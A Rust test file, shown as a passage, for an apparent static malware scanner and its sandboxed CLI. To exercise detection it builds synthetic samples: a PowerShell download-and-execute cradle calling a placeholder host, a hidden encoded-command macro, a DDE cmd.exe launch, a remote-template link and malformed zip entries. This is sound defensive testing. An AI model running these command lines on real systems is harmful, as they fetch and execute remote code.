//! End-to-end tests for the engine, sandboxed worker protocol and headless CLI.
//!
//! All samples are synthetic strings built inside the tests. No real malware
//! and no literal EICAR test string are written to disk. Temporary files live
//! under the OS temp directory and are removed on drop.

use std::cell::Cell;
use std::fs::{self, File};
use std::io::{Cursor, Write};
use std::path::{Path, PathBuf};
use std::process::{Command, Output};
use std::time::Instant;

use base64::engine::general_purpose::STANDARD as BASE64;
use base64::Engine as _;
use flate2::write::{GzEncoder, ZlibEncoder};
use flate2::Compression;
use zip::write::SimpleFileOptions;
use zip::{CompressionMethod, ZipWriter};

use powrx::engine::types::*;
use powrx::engine::util::sha256_hex;
use powrx::engine::analyze;
use powrx::hash_intel::HashIntel;
use powrx::sandbox::{
    SandboxErrorKind, SandboxLimits, SandboxRunner, SandboxedReport, ACTIVE_PROCESS_LIMIT,
    CPU_LIMIT_MS, MEMORY_LIMIT_BYTES, NOT_ENFORCED_BOUNDARIES, WALL_TIMEOUT_MS,
};

const CRADLE: &str = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/stage2.ps1')";

fn bin() -> &'static str {
    env!("CARGO_BIN_EXE_PowrX")
}

fn runner() -> SandboxRunner {
    SandboxRunner::with_worker_exe(bin())
}

struct TempDir {
    path: PathBuf,
}

impl TempDir {
    fn new(label: &str) -> Self {
        let safe: String = label
            .chars()
            .map(|c| if c.is_ascii_alphanumeric() { c } else { '-' })
            .collect();
        let path = std::env::temp_dir()
            .join("powrx-tests")
            .join(format!("{safe}-{}", uuid::Uuid::new_v4().simple()));
        fs::create_dir_all(&path).expect("create test temp dir");
        Self { path }
    }

    fn path(&self) -> &Path {
        &self.path
    }

    fn write(&self, name: &str, bytes: &[u8]) -> PathBuf {
        let file = self.path.join(name);
        if let Some(parent) = file.parent() {
            fs::create_dir_all(parent).expect("create parent");
        }
        fs::write(&file, bytes).expect("write test file");
        file
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = fs::remove_dir_all(&self.path);
    }
}

fn has(report: &ScanReport, id: &str) -> bool {
    report.findings.iter().any(|f| f.rule_id == id)
}

fn finding<'a>(report: &'a ScanReport, id: &str) -> &'a Finding {
    report
        .findings
        .iter()
        .find(|f| f.rule_id == id)
        .unwrap_or_else(|| panic!("missing finding {id}; have {:?}", ids(report)))
}

fn ids(report: &ScanReport) -> Vec<&str> {
    report.findings.iter().map(|f| f.rule_id.as_str()).collect()
}

fn scan_engine(name: &str, bytes: &[u8], intel: &[HashEntry]) -> ScanReport {
    analyze(name, bytes, intel, None)
}

fn build_zip(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut writer = ZipWriter::new(Cursor::new(Vec::new()));
    let options = SimpleFileOptions::default().compression_method(CompressionMethod::Stored);
    for (name, data) in entries {
        writer.start_file(*name, options).expect("start zip entry");
        writer.write_all(data).expect("write zip entry");
    }
    writer.finish().expect("finish zip").into_inner()
}

fn zlib(data: &[u8]) -> Vec<u8> {
    let mut encoder = ZlibEncoder::new(Vec::new(), Compression::default());
    encoder.write_all(data).unwrap();
    encoder.finish().unwrap()
}

fn gzip(data: &[u8]) -> Vec<u8> {
    let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
    encoder.write_all(data).unwrap();
    encoder.finish().unwrap()
}

fn utf16le(data: &str) -> Vec<u8> {
    let mut out = vec![0xff, 0xfe];
    for ch in data.chars() {
        let mut buf = [0u16; 2];
        for unit in ch.encode_utf16(&mut buf) {
            out.extend_from_slice(&unit.to_le_bytes());
        }
    }
    out
}

/// Build a minimal but structurally valid PE32+ image inside `min(pe_len)`
/// bytes. `rwx` marks the single executable section writable; `high_entropy`
/// fills it with a uniform byte permutation (Shannon entropy 8.0).
fn minimal_pe(rwx: bool, high_entropy: bool) -> Vec<u8> {
    const E_LFANEW: usize = 0x80;
    const OPT_SIZE: usize = 0xF0;
    const SEC_RAW: usize = 0x200;
    const SEC_SIZE: usize = 0x200;
    let total = 0x400;
    let mut pe = vec![0u8; total];
    pe[0..2].copy_from_slice(b"MZ");
    pe[0x3c..0x40].copy_from_slice(&(E_LFANEW as u32).to_le_bytes());
    pe[E_LFANEW..E_LFANEW + 4].copy_from_slice(b"PE\0\0");
    let coff = E_LFANEW + 4;
    pe[coff..coff + 2].copy_from_slice(&0x8664u16.to_le_bytes()); // AMD64
    pe[coff + 2..coff + 4].copy_from_slice(&1u16.to_le_bytes()); // one section
    pe[coff + 16..coff + 18].copy_from_slice(&(OPT_SIZE as u16).to_le_bytes());
    pe[coff + 18..coff + 20].copy_from_slice(&0x0022u16.to_le_bytes());
    let opt = coff + 20;
    pe[opt..opt + 2].copy_from_slice(&0x20bu16.to_le_bytes()); // PE32+
    pe[opt + 108..opt + 112].copy_from_slice(&16u32.to_le_bytes()); // data directories
    let sec = opt + OPT_SIZE;
    pe[sec..sec + 5].copy_from_slice(b".text");
    pe[sec + 8..sec + 12].copy_from_slice(&(SEC_SIZE as u32).to_le_bytes());
    pe[sec + 12..sec + 16].copy_from_slice(&0x1000u32.to_le_bytes());
    pe[sec + 16..sec + 20].copy_from_slice(&(SEC_SIZE as u32).to_le_bytes());
    pe[sec + 20..sec + 24].copy_from_slice(&(SEC_RAW as u32).to_le_bytes());
    let flags: u32 = 0x6000_0020 | if rwx { 0x8000_0000 } else { 0 };
    pe[sec + 36..sec + 40].copy_from_slice(&flags.to_le_bytes());
    let data = &mut pe[SEC_RAW..SEC_RAW + SEC_SIZE];
    if high_entropy {
        for (i, b) in data.iter_mut().enumerate() {
            *b = ((i * 131 + 17) & 0xff) as u8;
        }
    } else {
        data.fill(0x90);
    }
    pe
}

fn cli(dir: &TempDir, args: &[&str]) -> Output {
    Command::new(bin())
        .args(args)
        .env("POWRX_HASHES", dir.path().join("no-such-hashes.txt"))
        .output()
        .expect("run powrx binary")
}

fn parse_cli_json(output: &Output) -> SandboxedReport {
    assert!(
        output.status.success(),
        "status {:?}, stderr: {}",
        output.status.code(),
        String::from_utf8_lossy(&output.stderr)
    );
    serde_json::from_slice(&output.stdout).unwrap_or_else(|e| {
        panic!(
            "invalid JSON ({e}): {}",
            String::from_utf8_lossy(&output.stdout)
        )
    })
}

// ---------------------------------------------------------------------------
// Sandbox + CLI
// ---------------------------------------------------------------------------

#[test]
fn cli_scan_clean_file_json_and_readable() {
    let dir = TempDir::new("cli clean");
    let bytes = b"Quarterly planning notes for the garden club.\nBring seeds and a thermos.\n";
    let file = dir.write("meeting notes.txt", bytes);
    let path = file.to_str().unwrap();

    let out = cli(&dir, &["--scan", path, "--json"]);
    let parsed = parse_cli_json(&out);
    let report = &parsed.report;
    let receipt = &parsed.receipt;

    assert_eq!(report.verdict, Verdict::Clean);
    assert_eq!(report.score, 0);
    assert!(report.findings.is_empty(), "{:?}", ids(report));
    assert_eq!(report.file_name, "meeting notes.txt");
    assert_eq!(report.sha256, sha256_hex(bytes));
    assert_eq!(report.size_bytes, bytes.len() as u64);
    assert_eq!(report.type_info.kind, FileKind::Text);
    assert!(report.modified_unix.is_some());
    assert_eq!(report.coverage.raw_bytes_scanned, bytes.len() as u64);
    assert_eq!(report.coverage.raw_coverage_percent, 100.0);
    assert_eq!(report.coverage.raw_bits_scanned, bytes.len() as u64 * 8);
    assert_eq!(report.coverage.layers.len(), 1);
    assert!(report.coverage.caveats.is_empty());
    assert!(report.coverage.entropy > 3.0 && report.coverage.entropy < 6.5);
    assert!(report.coverage.printable_percent > 95.0);

    // Receipt and boundaries.
    assert!(receipt.job_id.starts_with("job-"));
    assert!(receipt.worker_pid.is_some());
    assert!(receipt.worker_exe.ends_with("PowrX.exe") || receipt.worker_exe.ends_with("PowrX"));
    #[cfg(windows)]
    assert!(receipt.job_object_assigned);
    assert!(receipt.staging_removed);
    assert!(receipt.stdout_protocol_ok);
    assert_eq!(receipt.worker_exit_code, Some(0));
    assert!(!receipt.timed_out && !receipt.cancelled);
    assert_eq!(receipt.limits.wall_timeout_ms, WALL_TIMEOUT_MS);
    assert_eq!(receipt.limits.cpu_limit_ms, CPU_LIMIT_MS);
    assert_eq!(receipt.limits.memory_limit_bytes, MEMORY_LIMIT_BYTES);
    assert_eq!(receipt.limits.active_process_limit, ACTIVE_PROCESS_LIMIT);
    assert!(!receipt.enforced.is_empty());
    assert_eq!(receipt.not_enforced.len(), NOT_ENFORCED_BOUNDARIES.len());
    let honest = receipt.not_enforced.join(" ");
    assert!(honest.contains("shares the same Windows kernel"));
    assert!(honest.contains("No OS-level network egress block"));
    assert!(honest.contains("Static analysis only"));
    assert!(receipt.enforced.join(" ").contains("Job Object"));

    // Ephemeral job directory is gone.
    let job_dir = std::env::temp_dir()
        .join("powrx")
        .join("jobs")
        .join(&receipt.job_id);
    assert!(!job_dir.exists(), "job dir not cleaned: {}", job_dir.display());

    // Readable mode.
    let readable = cli(&dir, &["--scan", path]);
    assert!(readable.status.success());
    let text = String::from_utf8_lossy(&readable.stdout);
    assert!(text.contains("Verdict : CLEAN  (score 0/100)"), "{text}");
    assert!(text.contains("Findings: none"), "{text}");
    assert!(text.contains("process isolation is not kernel isolation"), "{text}");
    assert!(text.contains(&report.sha256), "{text}");
}

#[test]
fn sandbox_progress_cancel_timeout_and_cleanup() {
    let dir = TempDir::new("sandbox controls");
    let file = dir.write("sample.txt", CRADLE.as_bytes());
    let intel: Vec<HashEntry> = Vec::new();

    // Normal run with progress.
    let mut events: Vec<(u8, String)> = Vec::new();
    let result = runner()
        .scan_file(&file, &intel, &mut |p, phase| events.push((p, phase.to_string())), &|| false)
        .expect("scan succeeds");
    assert!(has(&result.report, "PS_DOWNLOAD_EXEC"));
    assert!(
        events.iter().any(|(p, _)| *p == 100),
        "worker never reported 100%: {events:?}"
    );
    assert!(result.receipt.staging_removed);
    assert!(result.receipt.duration_ms >= 1);
    let job_dir = std::env::temp_dir()
        .join("powrx")
        .join("jobs")
        .join(&result.receipt.job_id);
    assert!(!job_dir.exists());

    // Cooperative cancel after launch.
    let calls = Cell::new(0usize);
    let cancelled = runner().scan_file(
        &file,
        &intel,
        &mut |_, _| {},
        &|| {
            let n = calls.get() + 1;
            calls.set(n);
            n > 1
        },
    );
    match cancelled {
        Err(err) => assert_eq!(err.kind, SandboxErrorKind::Cancelled, "{err}"),
        Ok(result) => panic!(
            "cancel was ignored; report verdict {:?} in {} ms",
            result.report.verdict, result.receipt.duration_ms
        ),
    }

    // Host wall-clock timeout.
    let tight = runner().with_limits(SandboxLimits {
        wall_timeout_ms: 1,
        ..SandboxLimits::default()
    });
    let timed_out = tight.scan_file_simple(&file, &intel);
    match timed_out {
        Err(err) => assert_eq!(err.kind, SandboxErrorKind::Timeout, "{err}"),
        Ok(result) => panic!(
            "timeout was not enforced; job took {} ms",
            result.receipt.duration_ms
        ),
    }

    // Simple runner helper.
    let simple = runner().scan_file_simple(&file, &intel).expect("simple scan");
    assert!(simple.receipt.staging_removed);
}

#[test]
fn sandbox_rejects_missing_and_oversized_inputs() {
    let dir = TempDir::new("sandbox input limits");
    let missing = dir.path().join("nope.bin");
    let err = runner().scan_file_simple(&missing, &[]).unwrap_err();
    assert_eq!(err.kind, SandboxErrorKind::Input, "{err}");

    let dir_as_file = dir.path().to_path_buf();
    let err = runner().scan_file_simple(&dir_as_file, &[]).unwrap_err();
    assert_eq!(err.kind, SandboxErrorKind::Input, "{err}");

    let huge = dir.path().join("huge.bin");
    {
        let f = File::create(&huge).unwrap();
        f.set_len(MAX_SAMPLE_BYTES + 1).unwrap();
    }
    let started = Instant::now();
    let err = runner().scan_file_simple(&huge, &[]).unwrap_err();
    assert_eq!(err.kind, SandboxErrorKind::TooLarge, "{err}");
    assert!(err.message.contains("1.00 GB"), "{err}");
    assert!(
        started.elapsed().as_secs() < 5,
        "oversized file should be rejected before staging"
    );
    // No stage copy should have been made for the rejected file.
    let jobs = std::env::temp_dir().join("powrx").join("jobs");
    if let Ok(entries) = fs::read_dir(&jobs) {
        for entry in entries.flatten() {
            assert_ne!(
                entry.path().file_name().and_then(|n| n.to_str()),
                Some("huge.bin"),
                "unexpected staged file"
            );
        }
    }
}

#[test]
fn cli_help_version_and_error_exit_codes() {
    let dir = TempDir::new("cli misc");
    let help = cli(&dir, &["--help"]);
    assert!(help.status.success());
    let text = String::from_utf8_lossy(&help.stdout);
    assert!(text.contains("USAGE"));
    assert!(text.contains("--powrx-worker"));
    assert!(text.contains("Process isolation is not kernel isolation"));

    let version = cli(&dir, &["--version"]);
    assert!(version.status.success());
    assert!(String::from_utf8_lossy(&version.stdout).contains("PowrX 0.1.0"));

    let bad = cli(&dir, &["--definitely-not-a-flag"]);
    assert_eq!(bad.status.code(), Some(2));

    let missing = cli(&dir, &["--scan", dir.path().join("missing.bin").to_str().unwrap()]);
    assert_eq!(missing.status.code(), Some(1));
    assert!(String::from_utf8_lossy(&missing.stderr).contains("scan failed"));

    let no_scan = cli(&dir, &["--json"]);
    assert_eq!(no_scan.status.code(), Some(2));

    // Directory passed to --scan is rejected cleanly.
    let dir_arg = cli(&dir, &["--scan", dir.path().to_str().unwrap()]);
    assert_eq!(dir_arg.status.code(), Some(1));
}

// ---------------------------------------------------------------------------
// Script rules and decoding layers
// ---------------------------------------------------------------------------

#[test]
fn powershell_cradle_is_suspicious_and_encoded_command_is_decoded() {
    let report = scan_engine("dropper.ps1", CRADLE.as_bytes(), &[]);
    assert_eq!(report.verdict, Verdict::Suspicious);
    assert_eq!(report.score, 34);
    assert_eq!(ids(&report), vec!["PS_DOWNLOAD_EXEC"]);
    let f = finding(&report, "PS_DOWNLOAD_EXEC");
    assert_eq!(f.severity, Severity::High);
    assert_eq!(f.evidence.layer, "Raw bytes");
    assert!(f.evidence.offset.is_some());
    assert!(f.evidence.hex.as_ref().unwrap().contains("49 45 58"));
    assert!(f.evidence.ascii.as_ref().unwrap().contains("IEX"));

    let encoded = BASE64.encode(CRADLE.as_bytes());
    let script = format!("powershell.exe -NoProfile -EncodedCommand {encoded}");
    let report = scan_engine("launcher.txt", script.as_bytes(), &[]);
    assert!(has(&report, "PS_ENCODED_COMMAND"), "{:?}", ids(&report));
    assert!(has(&report, "PS_DOWNLOAD_EXEC"), "{:?}", ids(&report));
    let decoded_finding = finding(&report, "PS_DOWNLOAD_EXEC");
    assert!(
        decoded_finding.evidence.layer.contains("Base64 @ 0x"),
        "{}",
        decoded_finding.evidence.layer
    );
    assert!(
        report
            .coverage
            .layers
            .iter()
            .any(|l| l.kind == "base64" && l.status == LayerStatus::Scanned),
        "{:?}",
        report.coverage.layers
    );
    assert_eq!(report.verdict, Verdict::Malicious);
    assert_eq!(report.score, 66);
    assert!(report.coverage.derived_bytes > 0);
}

#[test]
fn utf16le_text_is_decoded_into_a_scanned_layer() {
    let bytes = utf16le(CRADLE);
    let report = scan_engine("message.txt", &bytes, &[]);
    assert_eq!(report.type_info.kind, FileKind::Text);
    let f = finding(&report, "PS_DOWNLOAD_EXEC");
    assert!(f.evidence.layer.contains("UTF-16LE decoded"), "{}", f.evidence.layer);
    assert!(
        report
            .coverage
            .layers
            .iter()
            .any(|l| l.kind == "utf16" && l.name.contains("UTF-16LE decoded")),
        "{:?}",
        report.coverage.layers
    );
    assert_eq!(report.verdict, Verdict::Suspicious);
}

#[test]
fn clean_text_and_empty_file_are_clean() {
    let clean = b"Team offsite agenda:\n- Review the roadmap\n- Lunch\n";
    let report = scan_engine("agenda.txt", clean, &[]);
    assert_eq!(report.verdict, Verdict::Clean);
    assert!(report.findings.is_empty());
    assert_eq!(report.coverage.layers.len(), 1);

    let empty = scan_engine("empty.txt", b"", &[]);
    assert_eq!(empty.verdict, Verdict::Clean);
    assert_eq!(empty.size_bytes, 0);
    assert_eq!(empty.coverage.raw_coverage_percent, 100.0);
    assert_eq!(
        empty.sha256,
        "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
    );
    assert!(empty.findings.is_empty());
    assert!(empty.coverage.caveats.is_empty());
}

// ---------------------------------------------------------------------------
// Archives
// ---------------------------------------------------------------------------

#[test]
fn zip_entries_and_nested_zip_are_inspected() {
    let inner = build_zip(&[("payload.ps1", CRADLE.as_bytes())]);
    let outer = build_zip(&[
        ("scripts/dropper.ps1", CRADLE.as_bytes()),
        ("readme.txt", b"normal readme"),
        ("inner.zip", &inner),
    ]);
    let report = scan_engine("bundle.zip", &outer, &[]);
    assert_eq!(report.type_info.kind, FileKind::Zip);
    let f = finding(&report, "PS_DOWNLOAD_EXEC");
    assert_eq!(f.evidence.layer, "ZIP › scripts/dropper.ps1");
    let names: Vec<&str> = report.coverage.layers.iter().map(|l| l.name.as_str()).collect();
    assert!(names.contains(&"ZIP › scripts/dropper.ps1"), "{names:?}");
    assert!(names.contains(&"ZIP › inner.zip"), "{names:?}");
    assert!(names.contains(&"ZIP › inner.zip › payload.ps1"), "{names:?}");
    assert!(
        report
            .coverage
            .layers
            .iter()
            .any(|l| l.name == "ZIP › inner.zip › payload.ps1" && l.depth == 2),
        "{:?}",
        report.coverage.layers
    );
    assert_eq!(report.verdict, Verdict::Suspicious);
    assert!(report.coverage.caveats.is_empty(), "{:?}", report.coverage.caveats);
}

#[test]
fn zip_executables_use_structure_rules_not_self_embedding() {
    let pe = minimal_pe(true, false);

    // Executable entry under an executable name: no EMBEDDED_EXECUTABLE.
    let archive = build_zip(&[("bin/payload.exe", &pe), ("notes.txt", b"hello")]);
    let report = scan_engine("bundle.zip", &archive, &[]);
    assert!(has(&report, "ARCHIVE_EXECUTABLE"), "{:?}", ids(&report));
    assert!(has(&report, "PE_RWX_SECTION"), "{:?}", ids(&report));
    assert!(!has(&report, "EMBEDDED_EXECUTABLE"), "{:?}", ids(&report));
    assert!(!has(&report, "TYPE_MISMATCH_EXEC"), "{:?}", ids(&report));
    assert_eq!(report.score, 36);
    assert_eq!(report.verdict, Verdict::Suspicious);
    let detail = &finding(&report, "ARCHIVE_EXECUTABLE").detail;
    assert!(detail.contains("payload.exe (PE)"), "{detail}");

    // Same PE hidden in a .txt entry: embedded executable + RWX + archive entry.
    let disguised = build_zip(&[("payload.txt", &pe)]);
    let report = scan_engine("bundle.zip", &disguised, &[]);
    assert!(has(&report, "ARCHIVE_EXECUTABLE"), "{:?}", ids(&report));
    assert!(has(&report, "EMBEDDED_EXECUTABLE"), "{:?}", ids(&report));
    let f = finding(&report, "EMBEDDED_EXECUTABLE");
    assert_eq!(f.evidence.layer, "ZIP › payload.txt");
    assert_eq!(f.evidence.offset, Some(0));
    assert_eq!(report.verdict, Verdict::Malicious);
}

#[test]
fn zip_traversal_bomb_and_encrypted_entries_are_reported_and_skipped() {
    let mut zip = build_zip(&[
        ("readme0.txt", b"harmless content"),
        ("huge.bin", b"tiny actual payload"),
        ("secret.txt", b"hidden text"),
    ]);

    // 1. Traversal name: replace the 11-byte name in both local and central headers.
    let pos = zip
        .windows(11)
        .position(|w| w == b"readme0.txt")
        .expect("local name");
    zip[pos..pos + 11].copy_from_slice(b"../evil.txt");
    let pos2 = zip
        .windows(11)
        .rposition(|w| w == b"readme0.txt")
        .expect("central name");
    zip[pos2..pos2 + 11].copy_from_slice(b"../evil.txt");

    let local_headers: Vec<usize> = zip
        .windows(4)
        .enumerate()
        .filter(|(_, w)| *w == b"PK\x03\x04")
        .map(|(i, _)| i)
        .collect();
    let central_headers: Vec<usize> = zip
        .windows(4)
        .enumerate()
        .filter(|(_, w)| *w == b"PK\x01\x02")
        .map(|(i, _)| i)
        .collect();
    assert_eq!(local_headers.len(), 3, "local header count");
    assert_eq!(central_headers.len(), 3, "central header count");

    // 2. Bomb: entry 1 declares 600 MiB output from a few compressed bytes.
    let huge_declared: u32 = 600 * 1024 * 1024;
    zip[local_headers[1] + 22..local_headers[1] + 26].copy_from_slice(&huge_declared.to_le_bytes());
    zip[central_headers[1] + 24..central_headers[1] + 28]
        .copy_from_slice(&huge_declared.to_le_bytes());

    // 3. Encrypted: entry 2 has general-purpose bit 0 set in both headers.
    zip[local_headers[2] + 6] |= 1;
    zip[central_headers[2] + 8] |= 1;

    let report = scan_engine("hostile.zip", &zip, &[]);
    assert_eq!(report.type_info.kind, FileKind::Zip);
    assert!(has(&report, "ARCHIVE_PATH_TRAVERSAL"), "{:?}", ids(&report));
    assert!(has(&report, "ARCHIVE_BOMB"), "{:?}", ids(&report));
    assert!(has(&report, "ARCHIVE_ENCRYPTED_ENTRY"), "{:?}", ids(&report));
    assert_eq!(report.score, 30 + 26 + 8);
    assert_eq!(report.verdict, Verdict::Suspicious);

    let traversal = finding(&report, "ARCHIVE_PATH_TRAVERSAL");
    assert!(traversal.detail.contains("../evil.txt"), "{}", traversal.detail);
    let bomb = finding(&report, "ARCHIVE_BOMB");
    assert!(bomb.detail.contains("huge.bin"), "{}", bomb.detail);
    let encrypted = finding(&report, "ARCHIVE_ENCRYPTED_ENTRY");
    assert!(encrypted.detail.contains("secret.txt"), "{}", encrypted.detail);

    // Skipped entries are visible as skipped layers and caveats.
    let skipped: Vec<&str> = report
        .coverage
        .layers
        .iter()
        .filter(|l| l.status == LayerStatus::Skipped)
        .map(|l| l.name.as_str())
        .collect();
    assert!(skipped.iter().any(|n| n.contains("huge.bin")), "{skipped:?}");
    assert!(skipped.iter().any(|n| n.contains("secret.txt")), "{skipped:?}");
    let caveats = report.coverage.caveats.join("\n");
    assert!(caveats.contains("bomb-like"), "{caveats}");
    assert!(caveats.contains("encrypted"), "{caveats}");
    // The traversal entry itself is still scanned.
    assert!(
        report
            .coverage
            .layers
            .iter()
            .any(|l| l.name.contains("../evil.txt") && l.status == LayerStatus::Scanned),
        "{:?}",
        report.coverage.layers
    );
}

// ---------------------------------------------------------------------------
// OOXML and PDF
// ---------------------------------------------------------------------------

fn docx_package(document: &[u8], vba: Option<&[u8]>, rels: Option<&str>) -> Vec<u8> {
    let content_types = br#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
<Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
<Default Extension="xml" ContentType="application/xml"/>
<Override PartName="/word/document.xml" ContentType="application/vnd.ms-word.document.macroEnabled.main+xml"/>
</Types>"#;
    let mut entries: Vec<(&str, &[u8])> = vec![
        ("[Content_Types].xml", content_types.as_slice()),
        ("word/document.xml", document),
    ];
    if let Some(rels) = rels {
        entries.push(("word/_rels/settings.xml.rels", rels.as_bytes()));
    }
    if let Some(vba) = vba {
        entries.push(("word/vbaProject.bin", vba));
    }
    build_zip(&entries)
}

fn synthetic_vba(autoexec: bool, suspicious_api: bool) -> Vec<u8> {
    let mut out = Vec::new();
    if autoexec {
        out.extend_from_slice(b"Sub AutoOpen()\n");
    }
    out.extend_from_slice(b"Sub Workbook_Open()\nEnd Sub\n");
    if suspicious_api {
        out.extend_from_slice(b"Set sh = CreateObject(\"WScript.Shell\")\nsh.Run \"powershell -nop -w hidden -enc AAAA\"\n");
        out.extend_from_slice(b"CreateObject(\"MSXML2.XMLHTTP\")\nADODB.Stream\nWinHttp.WinHttpRequest.5.1\n");
    }
    out.extend_from_slice(b"\x00\x01\x02");
    out
}

#[test]
fn ooxml_docm_macro_remote_template_and_dde() {
    let rels = r#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://example.invalid/evil.dotm" TargetMode="External"/>
</Relationships>"#;
    let document = br#"<?xml version="1.0"?><w:document><w:body><w:p><w:r><w:instrText> DDEAUTO c:\windows\system32\cmd.exe "/c calc.exe" </w:instrText></w:r></w:p></w:body></w:document>"#;
    let package = docx_package(document, Some(&synthetic_vba(true, true)), Some(rels));
    let report = scan_engine("quarterly-report.docm", &package, &[]);
    assert_eq!(report.type_info.kind, FileKind::OoxmlWord);
    for id in [
        "OOXML_DDE",
        "OOXML_REMOTE_RELATION",
        "OOXML_MACRO_AUTOEXEC",
        "OOXML_MACRO_SUSPICIOUS_API",
        "OOXML_VBA_PROJECT",
    ] {
        assert!(has(&report, id), "missing {id}; got {:?}", ids(&report));
    }
    assert!(!has(&report, "TYPE_MISMATCH_EXEC"));
    assert_eq!(report.verdict, Verdict::Malicious);
    assert_eq!(report.score, 100, "score caps at 100");

    let names: Vec<&str> = report.coverage.layers.iter().map(|l| l.name.as_str()).collect();
    assert!(names.iter().any(|n| n.ends_with("word/vbaProject.bin")), "{names:?}");
    assert!(names.iter().any(|n| n.ends_with("word/_rels/settings.xml.rels")), "{names:?}");
    let macro_hit = finding(&report, "OOXML_MACRO_SUSPICIOUS_API");
    assert!(macro_hit.evidence.layer.contains("extracted text"), "{}", macro_hit.evidence.layer);
    assert!(macro_hit.evidence.hex.is_some());
    let rel = finding(&report, "OOXML_REMOTE_RELATION");
    assert!(rel.detail.contains("evil.dotm"), "{}", rel.detail);
    assert!(rel.detail.contains("attachedTemplate"), "{}", rel.detail);
    let dde = finding(&report, "OOXML_DDE");
    assert!(
        dde.detail.contains("DDEAUTO") || dde.detail.contains("DDE target"),
        "{}",
        dde.detail
    );
}

#[test]
fn ooxml_macro_project_in_macro_free_extension_is_flagged() {
    let package = docx_package(
        b"<w:document><w:body>Hello from a plain document</w:body></w:document>",
        Some(&synthetic_vba(true, false)),
        None,
    );
    let report = scan_engine("report.docx", &package, &[]);
    assert_eq!(report.type_info.kind, FileKind::OoxmlWord);
    assert!(has(&report, "OOXML_VBA_IN_MACRO_FREE"), "{:?}", ids(&report));
    assert!(has(&report, "OOXML_MACRO_AUTOEXEC"), "{:?}", ids(&report));
    assert!(!has(&report, "OOXML_VBA_PROJECT"), "{:?}", ids(&report));
    assert_eq!(report.score, 55 + 20);
    assert_eq!(report.verdict, Verdict::Malicious);
}

#[test]
fn clean_docx_is_clean() {
    let package = docx_package(
        b"<w:document><w:body><w:p><w:r><w:t>Weekly status: all systems normal.</w:t></w:r></w:p></w:body></w:document>",
        None,
        None,
    );
    let report = scan_engine("status.docx", &package, &[]);
    assert_eq!(report.type_info.kind, FileKind::OoxmlWord);
    assert!(report.findings.is_empty(), "{:?}", ids(&report));
    assert_eq!(report.verdict, Verdict::Clean);
    assert!(report.coverage.caveats.is_empty(), "{:?}", report.coverage.caveats);
    assert!(
        report
            .coverage
            .layers
            .iter()
            .any(|l| l.name == "OOXML › word/document.xml" && l.status == LayerStatus::Scanned),
        "{:?}",
        report.coverage.layers
    );
}

#[test]
fn pdf_open_action_javascript_and_flate_stream_are_inspected() {
    let compressed = zlib(CRADLE.as_bytes());
    let mut pdf: Vec<u8> = Vec::new();
    pdf.extend_from_slice(b"%PDF-1.7\n%\xe2\xe3\xcf\xd3\n");
    pdf.extend_from_slice(
        b"1 0 obj\n<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (app.launchURL('http://example.invalid/p')) >> >>\nendobj\n",
    );
    pdf.extend_from_slice(
        format!(
            "2 0 obj\n<< /Length {} /Filter /FlateDecode >>\nstream\n",
            compressed.len()
        )
        .as_bytes(),
    );
    pdf.extend_from_slice(&compressed);
    pdf.extend_from_slice(b"\nendstream\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n");

    let report = scan_engine("invoice.pdf", &pdf, &[]);
    assert_eq!(report.type_info.kind, FileKind::Pdf);
    for id in ["PDF_JAVASCRIPT", "PDF_OPEN_ACTION_JS", "PDF_SUSPICIOUS_JS", "PS_DOWNLOAD_EXEC"] {
        assert!(has(&report, id), "missing {id}; got {:?}", ids(&report));
    }
    let ps = finding(&report, "PS_DOWNLOAD_EXEC");
    assert!(ps.evidence.layer.contains("FlateDecode stream #"), "{}", ps.evidence.layer);
    assert!(
        report
            .coverage
            .layers
            .iter()
            .any(|l| l.kind == "pdf_stream" && l.status == LayerStatus::Scanned),
        "{:?}",
        report.coverage.layers
    );
    assert_eq!(report.verdict, Verdict::Malicious);
    assert!(report.score >= 65);
    assert!(report.coverage.raw_coverage_percent == 100.0);
}

#[test]
fn pdf_encryption_and_unsupported_filters_are_disclosed() {
    let pdf = b"%PDF-1.4\n1 0 obj\n<< /Filter /LZWDecode /Encrypt 2 0 R >>\nstream\nabcdef\nendstream\nendobj\n%%EOF\n";
    let report = scan_engine("locked.pdf", pdf, &[]);
    assert_eq!(report.type_info.kind, FileKind::Pdf);
    assert_eq!(report.verdict, Verdict::Clean);
    let caveats = report.coverage.caveats.join("\n");
    assert!(caveats.contains("/Encrypt"), "{caveats}");
    assert!(caveats.contains("LZWDecode"), "{caveats}");
    assert!(
        report.notes.iter().any(|n| n.contains("coverage caveat")),
        "{:?}",
        report.notes
    );
}

// ---------------------------------------------------------------------------
// GZIP, filename tricks, hash intel
// ---------------------------------------------------------------------------

#[test]
fn gzip_payload_is_decompressed_and_scanned() {
    let bytes = gzip(CRADLE.as_bytes());
    let report = scan_engine("payload.gz", &bytes, &[]);
    assert_eq!(report.type_info.kind, FileKind::Gzip);
    let f = finding(&report, "PS_DOWNLOAD_EXEC");
    assert_eq!(f.evidence.layer, "GZIP › payload");
    let layer = report
        .coverage
        .layers
        .iter()
        .find(|l| l.kind == "gzip_payload")
        .expect("gzip layer");
    assert_eq!(layer.status, LayerStatus::Scanned);
    assert!(layer.bytes >= CRADLE.len() as u64);
    assert_eq!(report.verdict, Verdict::Suspicious);
    assert!(report.coverage.caveats.is_empty());
}

#[test]
fn double_extension_and_executable_type_mismatch() {
    let text = b"This is only a plain invoice description, nothing executable here.\n";
    let report = scan_engine("invoice.pdf.exe", text, &[]);
    assert!(has(&report, "DOUBLE_EXTENSION"), "{:?}", ids(&report));
    let double = finding(&report, "DOUBLE_EXTENSION");
    assert!(double.detail.contains("invoice.pdf.exe"), "{}", double.detail);
    assert_eq!(report.verdict, Verdict::Suspicious);
    assert_eq!(report.score, 30 + 8);

